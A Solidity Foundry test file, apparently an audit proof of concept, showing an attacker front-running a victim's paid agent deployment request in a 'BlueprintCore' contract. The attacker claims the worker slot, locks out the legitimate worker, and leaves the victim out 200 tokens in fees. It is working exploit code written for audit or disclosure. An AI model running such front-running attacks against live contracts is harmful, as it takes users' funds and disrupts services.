// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L13b1b2_r3 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _paidAgentRequest(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        reqId = blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "app.crestal.network", address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xB0B);
        address worker = vm.addr(0x1234);
        address attacker = vm.addr(0xA77AC);

        _setupPayment();
        mockToken.mint(victim, 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pidA = bytes32(uint256(111));
        bytes32 reqA = _paidAgentRequest(victim, pidA);

        vm.startPrank(worker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit worker pickup failed before attack");

        bytes32 pidB = bytes32(uint256(222));
        bytes32 reqB = _paidAgentRequest(victim, pidB);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (BlueprintCore.Status st, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint8(st), uint8(BlueprintCore.Status.Pickup), "request not picked up");
        assertEq(assignedWorker, attacker, "attacker did not steal worker slot");

        vm.startPrank(worker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        vm.stopPrank();
        assertFalse(okAfter, "worker pickup should be blocked by attacker");

        assertEq(mockToken.balanceOf(victim), 800e18, "victim fees not taken");
    }
}
